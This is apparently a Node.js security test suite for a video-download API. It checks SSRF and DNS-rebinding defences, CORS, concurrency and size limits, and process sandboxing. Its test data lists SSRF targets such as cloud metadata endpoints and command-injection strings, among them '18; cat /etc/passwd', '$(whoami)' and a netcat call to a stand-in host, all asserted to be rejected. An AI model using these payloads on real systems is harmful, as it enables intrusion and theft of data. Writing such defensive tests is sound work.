const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const net = require('node:net');
const fs = require('node:fs');
const fsp = require('node:fs/promises');
const path = require('node:path');
const { Readable } = require('node:stream');
const { createApp } = require('../src/app');
const config = require('../src/config');
const {
  validateVideoUrl,
  validateFormatId,
  isPrivateOrReservedIp,
  isPrivateOrLoopbackHost,
  isSafeHttpUrl,
  resolveAndValidatePublicHost,
  sanitizeDownloadFilename,
} = require('../src/utils/urlValidator');
const { createEgressProxy } = require('../src/utils/egressProxy');
const { createDownloadConcurrencyGuard } = require('../src/middleware/downloadConcurrency');
const {
  ExtractionError,
  createProcessRunner,
  createYtDlpService,
} = require('../src/services/ytDlpService');

const PUBLIC_DNS_STUB = async (hostname) => ({
  valid: true,
  hostname,
  addresses: [{ address: '93.184.216.34', family: 4 }],
});

function startSecurityTestServer(options = {}) {
  const defaultService = {
    getCachedAvailability() {
      return {
        ytDlpAvailable: true,
        ytDlpVersion: '2026.06.01',
        ffmpegAvailable: true,
        checked: true,
        lastCheckedAt: new Date().toISOString(),
      };
    },
    async extractMetadata(url, platform) {
      return {
        platform,
        sourceUrl: url,
        title: `Sample ${platform} Clip`,
        uploader: '@creator',
        thumbnail: 'https://cdn.tiktokcdn.com/thumb.jpg',
        durationSeconds: 18,
        formats: [
          {
            formatId: 'mp4_720p',
            label: '720p MP4',
            ext: 'mp4',
            resolution: '720x1280',
            fileSizeBytes: 1024,
            hasAudio: true,
            requiresMerge: false,
          },
        ],
      };
    },
    async downloadToTempFile(_url, _formatId, title) {
      const payload = Buffer.from('CLIPFETCH_TEST_PAYLOAD');
      return {
        filePath: '/tmp/test/video.mp4',
        fileSize: payload.length,
        fileName: sanitizeDownloadFilename(title || 'clip', 'mp4'),
        contentType: 'video/mp4',
        createReadStream: () => Readable.from(payload),
        async cleanup() {},
      };
    },
    ...(options.ytDlpService || {}),
  };

  const downloadConcurrency =
    options.downloadConcurrency ||
    createDownloadConcurrencyGuard({
      maxConcurrent: (options.config && options.config.maxConcurrentDownloads) || 2,
    });

  const app = createApp({
    ytDlpService: defaultService,
    config: options.config || {},
    logger: options.logger || { warn: () => {} },
    resolvePublicHost: options.resolvePublicHost || PUBLIC_DNS_STUB,
    downloadConcurrency,
  });

  return new Promise((resolve) => {
    const server = app.listen(0, '127.0.0.1', () => {
      const { port } = server.address();
      resolve({
        baseUrl: `http://127.0.0.1:${port}`,
        downloadConcurrency,
        close: () => new Promise((done) => server.close(done)),
      });
    });
  });
}

function sendProxyConnect(proxyPort, targetAuthority, authHeader = null) {
  return new Promise((resolve, reject) => {
    const req = http.request({
      host: '127.0.0.1',
      port: proxyPort,
      method: 'CONNECT',
      path: targetAuthority,
      headers: authHeader ? { 'Proxy-Authorization': authHeader } : {},
    });

    req.on('connect', (res, socket) => {
      socket.destroy();
      resolve({ statusCode: res.statusCode });
    });

    req.on('response', (res) => {
      res.resume();
      resolve({ statusCode: res.statusCode });
    });

    req.on('error', reject);
    req.end();
  });
}

test('SSRF URL validator blocks private/reserved IPs, custom ports, trailing dots, and unsupported domains', () => {
  // Valid platform URLs
  assert.equal(validateVideoUrl('https://www.tiktok.com/@creator/video/12345').valid, true);
  assert.equal(validateVideoUrl('https://tiktok.com:443/@creator/video/12345').valid, true);
  assert.equal(validateVideoUrl('https://m.facebook.com/watch/?v=12345').platform, 'Facebook');
  assert.equal(validateVideoUrl('https://instagram.com/reel/AbC123/').platform, 'Instagram');

  // Unsafe ports, trailing dots, credentials, non-HTTPS, raw IPs, control chars
  const blockedUrls = [
    'https://www.tiktok.com:8443/@creator/video/1',
    'https://www.tiktok.com:80/@creator/video/1',
    'https://www.tiktok.com./@creator/video/1',
    'http://www.instagram.com/reel/abc/',
    'file:///etc/passwd',
    'https://127.0.0.1/video',
    'https://[::1]/video',
    'https://169.254.169.254/latest/meta-data/',
    'https://10.0.0.1/internal',
    'https://172.16.0.5/internal',
    'https://192.168.1.1/router',
    'https://100.64.0.1/cgnat',
    'https://2130706433/decimal-loopback',
    'https://metadata.google.internal/computeMetadata/v1/',
    'https://www.tiktok.com.evil.com/video/1',
    'https://evil.com/https://www.tiktok.com/video/1',
    'https://user:pass@www.facebook.com/video/1',
    'https://www.tiktok.com/video/1\r\nX-Injected: 1',
  ];

  for (const bad of blockedUrls) {
    assert.equal(validateVideoUrl(bad).valid, false, `Expected URL to be rejected: ${bad}`);
  }

  // Thumbnail URL safety enforces HTTPS-only and blocks private/loopback/custom-port hosts
  assert.equal(isSafeHttpUrl('https://p16-sign.tiktokcdn.com/thumb.jpeg'), true);
  assert.equal(isSafeHttpUrl('http://p16-sign.tiktokcdn.com/thumb.jpeg'), false);
  assert.equal(isSafeHttpUrl('https://127.0.0.1/thumb.jpg'), false);
  assert.equal(isSafeHttpUrl('https://localhost./thumb.jpg'), false);
  assert.equal(isSafeHttpUrl('https://cdn.example.com:8080/thumb.jpg'), false);
});

test('IPv4 and IPv6 classifier blocks all private, loopback, link-local, metadata, CGNAT, and reserved ranges', () => {
  const blockedIps = [
    '0.0.0.0',
    '10.0.0.1',
    '10.255.255.254',
    '100.64.0.1',
    '100.127.255.254',
    '127.0.0.1',
    '127.255.255.254',
    '169.254.169.254',
    '172.16.0.1',
    '172.31.255.254',
    '192.0.0.1',
    '192.0.2.1',
    '192.168.0.1',
    '198.18.0.1',
    '198.51.100.1',
    '203.0.113.1',
    '224.0.0.1',
    '240.0.0.1',
    '255.255.255.255',
    '::',
    '::1',
    '::ffff:127.0.0.1',
    '::ffff:169.254.169.254',
    '::ffff:10.0.0.5',
    '64:ff9b::169.254.169.254',
    '2001:db8::1',
    '2001::1',
    '2002:7f00:0001::1',
    'fc00::1',
    'fd12:3456::1',
    'fe80::1',
    'fe80::1%eth0',
    'ff02::1',
    'not-an-ip',
  ];

  for (const ip of blockedIps) {
    assert.equal(isPrivateOrReservedIp(ip), true, `Expected IP to be blocked: ${ip}`);
  }

  const publicIps = [
    '1.1.1.1',
    '8.8.8.8',
    '93.184.216.34',
    '157.240.22.35',
    '2606:4700:4700::1111',
    '2a03:2880:f12f:83:face:b00c:0:25de',
  ];

  for (const ip of publicIps) {
    assert.equal(isPrivateOrReservedIp(ip), false, `Expected public IP to be allowed: ${ip}`);
  }

  assert.equal(isPrivateOrLoopbackHost('localhost.'), true);
  assert.equal(isPrivateOrLoopbackHost('foo.localhost'), true);
  assert.equal(isPrivateOrLoopbackHost('internal-service'), true);
  assert.equal(isPrivateOrLoopbackHost('metadata.google.internal.'), true);
});

test('DNS SSRF validator blocks private/metadata resolutions, mixed records, and fails closed on DNS errors', async () => {
  // Pure public records succeed
  const ok = await resolveAndValidatePublicHost('www.tiktok.com', {
    lookup: async () => [{ address: '23.45.67.89', family: 4 }],
  });
  assert.equal(ok.valid, true);
  assert.equal(ok.addresses[0].address, '23.45.67.89');

  // Metadata IP blocked
  const meta = await resolveAndValidatePublicHost('www.tiktok.com', {
    lookup: async () => [{ address: '169.254.169.254', family: 4 }],
  });
  assert.equal(meta.valid, false);
  assert.equal(meta.code, 'SSRF_BLOCKED');

  // Mixed public + private IPv6 loopback blocked (fail closed on any bad record)
  const mixed = await resolveAndValidatePublicHost('www.instagram.com', {
    lookup: async () => [
      { address: '157.240.22.35', family: 4 },
      { address: '::ffff:127.0.0.1', family: 6 },
    ],
  });
  assert.equal(mixed.valid, false);

  // DNS failure fails closed
  const dnsErr = await resolveAndValidatePublicHost('www.facebook.com', {
    lookup: async () => {
      throw new Error('ENOTFOUND');
    },
  });
  assert.equal(dnsErr.valid, false);
  assert.equal(dnsErr.code, 'SSRF_BLOCKED');

  // Empty DNS records fail closed
  const empty = await resolveAndValidatePublicHost('fb.watch', {
    lookup: async () => [],
  });
  assert.equal(empty.valid, false);
});

test('API routes fail closed with 403 SSRF_BLOCKED when DNS resolves to private IP and do not run yt-dlp or hold slots', async () => {
  let serviceCalled = false;
  const srv = await startSecurityTestServer({
    resolvePublicHost: async () => ({
      valid: false,
      error: 'Destination resolved to a restricted or non-public network address.',
      code: 'SSRF_BLOCKED',
    }),
    ytDlpService: {
      async extractMetadata() {
        serviceCalled = true;
        throw new Error('Should not be called');
      },
      async downloadToTempFile() {
        serviceCalled = true;
        throw new Error('Should not be called');
      },
    },
  });

  try {
    const extractRes = await fetch(`${srv.baseUrl}/api/extract`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://www.tiktok.com/@creator/video/123' }),
    });
    assert.equal(extractRes.status, 403);
    assert.equal((await extractRes.json()).code, 'SSRF_BLOCKED');

    const dlRes = await fetch(`${srv.baseUrl}/api/download`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://www.tiktok.com/@creator/video/123', formatId: 'best' }),
    });
    assert.equal(dlRes.status, 403);
    assert.equal((await dlRes.json()).code, 'SSRF_BLOCKED');
    assert.equal(serviceCalled, false);
    assert.equal(srv.downloadConcurrency.getStats().active, 0);
  } finally {
    await srv.close();
  }
});

test('Egress proxy enforces auth, HTTPS-only, port 443, DNS SSRF blocking, and IP pinning against DNS rebinding', async () => {
  // Dummy local TCP echo target to prove connectFn receives the pinned public IP (not the hostname!)
  const dummyTarget = net.createServer((socket) => {
    socket.end();
  });
  await new Promise((resolve) => dummyTarget.listen(0, '127.0.0.1', resolve));
  const dummyPort = dummyTarget.address().port;

  let connectCalls = [];
  let rebindAttempt = 0;

  const proxy = createEgressProxy({
    logger: { warn: () => {} },
    lookup: async (host) => {
      if (host === 'rebind.tiktokcdn.com') {
        rebindAttempt += 1;
        // First lookup returns public IP, second lookup simulates DNS rebinding to metadata IP
        return rebindAttempt === 1
          ? [{ address: '203.208.60.1', family: 4 }]
          : [{ address: '169.254.169.254', family: 4 }];
      }
      if (host === 'private-redirect.example.com') {
        return [{ address: '10.1.2.3', family: 4 }];
      }
      throw new Error('ENOTFOUND');
    },
    connectFn: (opts) => {
      connectCalls.push(opts);
      // Redirect dummy test socket to local listener while recording exact pinned IP passed by proxy
      return net.connect({ host: '127.0.0.1', port: dummyPort });
    },
  });

  try {
    const proxyUrl = await proxy.ensureStarted();
    const parsedProxy = new URL(proxyUrl);
    const proxyPort = Number(parsedProxy.port);
    const validAuth = `Basic ${Buffer.from(`${parsedProxy.username}:${parsedProxy.password}`).toString('base64')}`;

    // 1. Plain HTTP request is blocked with 403
    const plainRes = await new Promise((resolve, reject) => {
      const req = http.request(
        {
          host: '127.0.0.1',
          port: proxyPort,
          method: 'GET',
          path: 'http://www.tiktok.com/video/1',
          headers: { 'Proxy-Authorization': validAuth },
        },
        (res) => {
          res.resume();
          resolve(res.statusCode);
        },
      );
      req.on('error', reject);
      req.end();
    });
    assert.equal(plainRes, 403);

    // 2. Missing auth is rejected with 407
    const noAuth = await sendProxyConnect(proxyPort, 'rebind.tiktokcdn.com:443', null);
    assert.equal(noAuth.statusCode, 407);

    // 3. Disallowed port is blocked with 403
    const badPort = await sendProxyConnect(proxyPort, 'rebind.tiktokcdn.com:8080', validAuth);
    assert.equal(badPort.statusCode, 403);

    // 4. Raw metadata IP and localhost are blocked with 403
    const metaIp = await sendProxyConnect(proxyPort, '169.254.169.254:443', validAuth);
    assert.equal(metaIp.statusCode, 403);
    const localHost = await sendProxyConnect(proxyPort, 'localhost:443', validAuth);
    assert.equal(localHost.statusCode, 403);

    // 5. Redirect target resolving to private RFC1918 IP is blocked with 403
    const privateRedirect = await sendProxyConnect(proxyPort, 'private-redirect.example.com:443', validAuth);
    assert.equal(privateRedirect.statusCode, 403);
    assert.equal(connectCalls.length, 0);

    // 6. Valid public DNS connects directly to the pinned IP (203.208.60.1), never the hostname
    const validConnect = await sendProxyConnect(proxyPort, 'rebind.tiktokcdn.com:443', validAuth);
    assert.equal(validConnect.statusCode, 200);
    assert.equal(connectCalls.length, 1);
    assert.equal(connectCalls[0].host, '203.208.60.1');
    assert.equal(connectCalls[0].port, 443);

    // 7. Subsequent connection when DNS rebinds to 169.254.169.254 is blocked with 403
    const rebindBlocked = await sendProxyConnect(proxyPort, 'rebind.tiktokcdn.com:443', validAuth);
    assert.equal(rebindBlocked.statusCode, 403);
    assert.equal(connectCalls.length, 1);
  } finally {
    await proxy.close();
    await new Promise((done) => dummyTarget.close(done));
  }
});

test('Production CORS allows official Vercel frontend, rejects unauthorized origins, and fails closed when unconfigured or wildcard', async () => {
  // Case A: Production with official frontend configured
  const prodAllowed = await startSecurityTestServer({
    config: {
      nodeEnv: 'production',
      allowedOrigins: ['https://clip-fetch-web.vercel.app'],
    },
  });

  try {
    // Preflight OPTIONS from official frontend succeeds with 204 and exact origin
    const preflightOk = await fetch(`${prodAllowed.baseUrl}/api/download`, {
      method: 'OPTIONS',
      headers: {
        Origin: 'https://clip-fetch-web.vercel.app',
        'Access-Control-Request-Method': 'POST',
        'Access-Control-Request-Headers': 'Content-Type, Accept',
      },
    });
    assert.equal(preflightOk.status, 204);
    assert.equal(preflightOk.headers.get('access-control-allow-origin'), 'https://clip-fetch-web.vercel.app');
    assert.equal(preflightOk.headers.get('access-control-allow-credentials'), null);

    // Normal POST from official frontend succeeds
    const postOk = await fetch(`${prodAllowed.baseUrl}/api/extract`, {
      method: 'POST',
      headers: {
        Origin: 'https://clip-fetch-web.vercel.app',
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ url: 'https://www.tiktok.com/@creator/video/1' }),
    });
    assert.equal(postOk.status, 200);
    assert.equal(postOk.headers.get('access-control-allow-origin'), 'https://clip-fetch-web.vercel.app');
    assert.equal(postOk.headers.get('access-control-allow-credentials'), null);

    // Unauthorized origin (including subdomain-prefix spoofing) rejected with 403 and no ACAO header
    for (const evilOrigin of ['https://evil.example', 'https://clip-fetch-web.vercel.app.evil.com']) {
      const blocked = await fetch(`${prodAllowed.baseUrl}/api/extract`, {
        method: 'POST',
        headers: {
          Origin: evilOrigin,
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ url: 'https://www.tiktok.com/@creator/video/1' }),
      });
      assert.equal(blocked.status, 403);
      assert.equal(blocked.headers.get('access-control-allow-origin'), null);
      assert.equal((await blocked.json()).code, 'CORS_DENIED');

      const blockedPreflight = await fetch(`${prodAllowed.baseUrl}/api/download`, {
        method: 'OPTIONS',
        headers: {
          Origin: evilOrigin,
          'Access-Control-Request-Method': 'POST',
        },
      });
      assert.equal(blockedPreflight.status, 403);
      assert.equal(blockedPreflight.headers.get('access-control-allow-origin'), null);
    }
  } finally {
    await prodAllowed.close();
  }

  // Case B: Production with missing CORS_ORIGIN or wildcard '*' FAILS CLOSED
  for (const badOrigins of [[], ['*'], ['http://clip-fetch-web.vercel.app']]) {
    const warnings = [];
    const prodFailClosed = await startSecurityTestServer({
      logger: { warn: (msg) => warnings.push(msg) },
      config: {
        nodeEnv: 'production',
        allowedOrigins: badOrigins,
      },
    });

    try {
      assert.ok(warnings.length >= 1, 'Expected production warning when CORS_ORIGIN is missing or invalid');

      // Browser request with Origin fails closed (403)
      const browserRes = await fetch(`${prodFailClosed.baseUrl}/api/health`, {
        headers: { Origin: 'https://clip-fetch-web.vercel.app' },
      });
      assert.equal(browserRes.status, 403);
      assert.equal(browserRes.headers.get('access-control-allow-origin'), null);

      // Server-to-server health check without Origin still succeeds (200)
      const probeRes = await fetch(`${prodFailClosed.baseUrl}/api/health`);
      assert.equal(probeRes.status, 200);
      assert.equal(probeRes.headers.get('access-control-allow-origin'), null);
    } finally {
      await prodFailClosed.close();
    }
  }
});

test('Download concurrency limit enforces max 2 simultaneous jobs, rejects 3rd with HTTP 503, and recovers slots cleanly', async () => {
  const gates = [];
  let cleanupCount = 0;

  const srv = await startSecurityTestServer({
    config: { maxConcurrentDownloads: 2 },
    ytDlpService: {
      async downloadToTempFile(_url, _formatId, title, signal) {
        await new Promise((resolve, reject) => {
          const onAbort = () => reject(new ExtractionError('Request was cancelled.', 499, 'ABORTED'));
          if (signal && signal.aborted) return onAbort();
          if (signal) signal.addEventListener('abort', onAbort, { once: true });
          gates.push(() => {
            if (signal) signal.removeEventListener('abort', onAbort);
            resolve();
          });
        });

        const payload = Buffer.from('VIDEO_DATA');
        return {
          filePath: '/tmp/test/v.mp4',
          fileSize: payload.length,
          fileName: sanitizeDownloadFilename(title || 'clip', 'mp4'),
          contentType: 'video/mp4',
          createReadStream: () => Readable.from(payload),
          async cleanup() {
            cleanupCount += 1;
          },
        };
      },
    },
  });

  try {
    const startDownload = () =>
      fetch(`${srv.baseUrl}/api/download`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: 'https://www.tiktok.com/@creator/video/1', formatId: 'best' }),
      });

    // Launch 2 simultaneous downloads
    const dl1Promise = startDownload();
    const dl2Promise = startDownload();

    // Wait until both have entered downloadToTempFile
    while (gates.length < 2) {
      await new Promise((r) => setTimeout(r, 10));
    }
    assert.equal(srv.downloadConcurrency.getStats().active, 2);

    // 3rd simultaneous download MUST receive HTTP 503 with safe retry message
    const dl3Res = await startDownload();
    assert.equal(dl3Res.status, 503);
    assert.equal(dl3Res.headers.get('retry-after'), '10');
    const dl3Body = await dl3Res.json();
    assert.equal(dl3Body.code, 'SERVER_BUSY');
    assert.ok(dl3Body.error.toLowerCase().includes('try again'));

    // Release first 2 downloads and verify both succeed and release slots
    gates[0]();
    gates[1]();
    const [res1, res2] = await Promise.all([dl1Promise, dl2Promise]);
    assert.equal(res1.status, 200);
    assert.equal(res2.status, 200);
    assert.equal(await res1.text(), 'VIDEO_DATA');
    assert.equal(await res2.text(), 'VIDEO_DATA');

    await new Promise((r) => setTimeout(r, 30));
    assert.equal(srv.downloadConcurrency.getStats().active, 0);
    assert.equal(cleanupCount, 2);

    // Subsequent download succeeds after slots recover
    const dl4Promise = startDownload();
    while (gates.length < 3) {
      await new Promise((r) => setTimeout(r, 10));
    }
    gates[2]();
    const res4 = await dl4Promise;
    assert.equal(res4.status, 200);
    assert.equal(await res4.text(), 'VIDEO_DATA');
    await new Promise((r) => setTimeout(r, 25));
    assert.equal(srv.downloadConcurrency.getStats().active, 0);
  } finally {
    await srv.close();
  }
});

test('Concurrency slots recover on failure, timeout, and client cancellation without leaks', async () => {
  let mode = 'error';
  let abortObserved = false;

  const srv = await startSecurityTestServer({
    config: { maxConcurrentDownloads: 2 },
    ytDlpService: {
      async downloadToTempFile(_url, _formatId, _title, signal) {
        if (mode === 'error') {
          throw new ExtractionError('Extraction failed.', 502, 'EXTRACTION_FAILED');
        }
        if (mode === 'timeout') {
          throw new ExtractionError('Timed out.', 504, 'TIMEOUT');
        }
        if (mode === 'cancel') {
          await new Promise((_, reject) => {
            signal.addEventListener(
              'abort',
              () => {
                abortObserved = true;
                reject(new ExtractionError('Request was cancelled.', 499, 'ABORTED'));
              },
              { once: true },
            );
          });
        }
        const payload = Buffer.from('OK');
        return {
          filePath: '/tmp/test/ok.mp4',
          fileSize: payload.length,
          fileName: 'ok.mp4',
          contentType: 'video/mp4',
          createReadStream: () => Readable.from(payload),
          async cleanup() {},
        };
      },
    },
  });

  try {
    // 1. Failure releases slot
    const errRes = await fetch(`${srv.baseUrl}/api/download`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://fb.watch/abc/', formatId: 'best' }),
    });
    assert.equal(errRes.status, 502);
    assert.equal(srv.downloadConcurrency.getStats().active, 0);

    // 2. Timeout releases slot
    mode = 'timeout';
    const timeoutRes = await fetch(`${srv.baseUrl}/api/download`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://fb.watch/abc/', formatId: 'best' }),
    });
    assert.equal(timeoutRes.status, 504);
    assert.equal(srv.downloadConcurrency.getStats().active, 0);

    // 3. Client cancellation aborts download and releases slot
    mode = 'cancel';
    const ac = new AbortController();
    const cancelPromise = fetch(`${srv.baseUrl}/api/download`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://fb.watch/abc/', formatId: 'best' }),
      signal: ac.signal,
    }).catch(() => null);

    await new Promise((r) => setTimeout(r, 30));
    ac.abort();
    await cancelPromise;
    await new Promise((r) => setTimeout(r, 50));
    assert.equal(abortObserved, true);
    assert.equal(srv.downloadConcurrency.getStats().active, 0);

    // 4. Subsequent normal download works cleanly
    mode = 'success';
    const okRes = await fetch(`${srv.baseUrl}/api/download`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://fb.watch/abc/', formatId: 'best' }),
    });
    assert.equal(okRes.status, 200);
    assert.equal(await okRes.text(), 'OK');
    await new Promise((r) => setTimeout(r, 25));
    assert.equal(srv.downloadConcurrency.getStats().active, 0);
  } finally {
    await srv.close();
  }
});

test('File-size limits, streaming byte enforcement, and JSON payload size limits are enforced with cleanup', async () => {
  let oversizedCleanup = false;
  let streamOverflowCleanup = false;
  let scenario = 'oversized-header';

  const srv = await startSecurityTestServer({
    config: { maxFileSizeMb: 1, maxConcurrentDownloads: 2 },
    ytDlpService: {
      async downloadToTempFile() {
        if (scenario === 'oversized-header') {
          return {
            filePath: '/tmp/test/big.mp4',
            fileSize: 2 * 1024 * 1024, // 2 MB > 1 MB cap
            fileName: 'big.mp4',
            contentType: 'video/mp4',
            createReadStream: () => Readable.from(Buffer.alloc(16)),
            async cleanup() {
              oversizedCleanup = true;
            },
          };
        }
        // Valid initial chunk sent, then stream attempts to exceed declared size / server limit mid-stream
        return {
          filePath: '/tmp/test/sneaky.mp4',
          fileSize: 1024,
          fileName: 'sneaky.mp4',
          contentType: 'video/mp4',
          createReadStream: () => {
            let step = 0;
            return new Readable({
              read() {
                step += 1;
                if (step === 1) {
                  this.push(Buffer.alloc(256, 0x41));
                } else if (step === 2) {
                  setTimeout(() => {
                    if (!this.destroyed) {
                      this.push(Buffer.alloc(2048, 0x42));
                    }
                  }, 15);
                } else {
                  this.push(null);
                }
              },
            });
          },
          async cleanup() {
            streamOverflowCleanup = true;
          },
        };
      },
    },
  });

  try {
    // 1. Oversized JSON payload (>16kb) gets 413 PAYLOAD_TOO_LARGE
    const bigJsonRes = await fetch(`${srv.baseUrl}/api/extract`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: `https://www.tiktok.com/${'a'.repeat(20000)}` }),
    });
    assert.equal(bigJsonRes.status, 413);
    assert.equal((await bigJsonRes.json()).code, 'PAYLOAD_TOO_LARGE');

    // 2. Oversized file rejected before streaming with 413 and cleaned up
    const bigFileRes = await fetch(`${srv.baseUrl}/api/download`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://www.instagram.com/reel/abc/', formatId: 'best' }),
    });
    assert.equal(bigFileRes.status, 413);
    assert.equal((await bigFileRes.json()).code, 'FILE_TOO_LARGE');
    assert.equal(oversizedCleanup, true);
    assert.equal(srv.downloadConcurrency.getStats().active, 0);

    // 3. Stream exceeding maxBytes is terminated mid-stream with cleanup and slot recovery
    scenario = 'stream-overflow';
    let streamAborted = false;
    try {
      const res = await fetch(`${srv.baseUrl}/api/download`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: 'https://www.instagram.com/reel/abc/', formatId: 'best' }),
      });
      await res.arrayBuffer();
    } catch {
      streamAborted = true;
    }
    await new Promise((r) => setTimeout(r, 50));
    assert.equal(streamAborted, true);
    assert.equal(streamOverflowCleanup, true);
    assert.equal(srv.downloadConcurrency.getStats().active, 0);
  } finally {
    await srv.close();
  }
});

test('Process runner enforces timeouts, abort cleanup, sanitized env, and temp symlink rejection', async () => {
  const runner = createProcessRunner();

  // 1. Real child timeout terminates process cleanly
  await assert.rejects(
    () => runner.runBinary(process.execPath, ['-e', 'setTimeout(() => {}, 10000)'], { timeoutMs: 120 }),
    (err) => err instanceof ExtractionError && err.statusCode === 504 && err.code === 'TIMEOUT',
  );
  assert.equal(runner.getActiveCount(), 0);

  // 2. Real child abort terminates process cleanly
  const ac = new AbortController();
  const running = runner.runBinary(process.execPath, ['-e', 'setTimeout(() => {}, 10000)'], {
    timeoutMs: 10000,
    signal: ac.signal,
  });
  setTimeout(() => ac.abort(), 40);
  await assert.rejects(
    () => running,
    (err) => err instanceof ExtractionError && err.code === 'ABORTED',
  );
  assert.equal(runner.getActiveCount(), 0);

  // 3. Child environment does NOT inherit server secrets like CORS_ORIGIN or custom secrets
  const originalSecret = process.env.CLIPFETCH_TEST_SECRET;
  process.env.CLIPFETCH_TEST_SECRET = 'super-secret-value';
  try {
    const { stdout } = await runner.runBinary(
      process.execPath,
      ['-e', 'process.stdout.write(JSON.stringify({ secret: process.env.CLIPFETCH_TEST_SECRET || null, noProxy: process.env.NO_PROXY }))'],
      { timeoutMs: 5000, proxyUrl: 'http://clipfetch:tok@127.0.0.1:4444' },
    );
    const parsed = JSON.parse(stdout);
    assert.equal(parsed.secret, null);
    assert.equal(parsed.noProxy, '');
  } finally {
    if (originalSecret === undefined) {
      delete process.env.CLIPFETCH_TEST_SECRET;
    } else {
      process.env.CLIPFETCH_TEST_SECRET = originalSecret;
    }
  }

  // 4. Temp directory symlink output is rejected and temp folder is deleted
  let createdJobDir = null;
  const service = createYtDlpService({
    useEgressProxy: false,
    resolvePublicHost: PUBLIC_DNS_STUB,
    runBinary: async (_bin, args) => {
      const outIdx = args.indexOf('--output');
      const outputTemplate = args[outIdx + 1];
      createdJobDir = path.dirname(outputTemplate);
      await fsp.symlink('/etc/hosts', path.join(createdJobDir, 'video.mp4'));
      return { stdout: '', stderr: '' };
    },
  });

  await assert.rejects(
    () => service.downloadToTempFile('https://www.tiktok.com/@user/video/1', 'best', 'test'),
    (err) => err instanceof ExtractionError && err.code === 'INVALID_OUTPUT',
  );
  assert.ok(createdJobDir);
  assert.equal(fs.existsSync(createdJobDir), false, 'Temp directory must be removed after rejected symlink');
});

test('Command injection payloads are rejected and security headers are set on responses', async () => {
  const injectionPayloads = [
    '--exec=id',
    '-f',
    '18; cat /etc/passwd',
    '$(whoami)',
    '`id`',
    '18 | nc evil 4444',
    'best\n--exec=id',
  ];
  for (const payload of injectionPayloads) {
    assert.equal(validateFormatId(payload).valid, false, `Expected formatId to be rejected: ${payload}`);
  }

  const srv = await startSecurityTestServer();
  try {
    const healthRes = await fetch(`${srv.baseUrl}/api/health`);
    assert.equal(healthRes.status, 200);
    assert.equal(healthRes.headers.get('x-powered-by'), null);
    assert.equal(healthRes.headers.get('x-content-type-options'), 'nosniff');
    assert.equal(healthRes.headers.get('referrer-policy'), 'no-referrer');
    assert.ok((healthRes.headers.get('content-security-policy') || '').includes("default-src 'none'"));

    const extractRes = await fetch(`${srv.baseUrl}/api/extract`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://www.tiktok.com/@creator/video/1' }),
    });
    assert.equal(extractRes.status, 200);
    assert.equal(extractRes.headers.get('cache-control'), 'no-store');
  } finally {
    await srv.close();
  }
});
